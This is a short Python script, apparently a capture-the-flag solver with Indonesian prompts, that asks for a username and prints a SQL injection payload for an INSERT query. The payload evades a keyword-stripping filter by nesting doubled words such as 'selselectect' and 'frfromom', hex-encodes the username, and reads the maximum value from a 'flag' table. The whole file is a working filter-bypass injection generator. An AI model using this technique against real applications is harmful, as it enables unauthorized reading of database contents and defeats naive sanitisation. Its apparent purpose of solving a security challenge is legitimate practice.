import binascii
import random
import string


def make_rand(length=6):
    return ''.join(random.choices(string.ascii_letters + string.digits, k=length))


def build_payload():
    print("="*50)
    print("   SOLVER FINAL (FIXED TYPO)")
    print("="*50)

    input_user = input("[?] Masukkan Username Login kamu: ").strip()
    if not input_user:
        return

    hex_user = "0x" + binascii.hexlify(input_user.encode()).decode()

    uid_fake = make_rand()
    print(f"[*] Menggunakan ID Unik: {uid_fake}")

    bogus_where = "wherwheree"

    q_user = f"(selselectect(id)frfromom(ususerers){bogus_where}(ususerername={hex_user}))"

    q_flag = "(selselectect(max(flflagag))frfromom(flflagag))"

    inj = f"1'),('{uid_fake}',{q_user},{q_flag})"

    blocked_words = ["select", "from", "union", "flag", "user", "where", "/*"]
    masked_view = inj
    for b in blocked_words:
        masked_view = masked_view.replace(b, "")

    pad = masked_view[::-1]
    payload_akhir = f"{inj}#{pad}"

    print("\n[+] Copy Payload di bawah ini:")
    print("-" * 20)
    print(payload_akhir)
    print("-" * 20)


if __name__ == "__main__":
    build_payload()
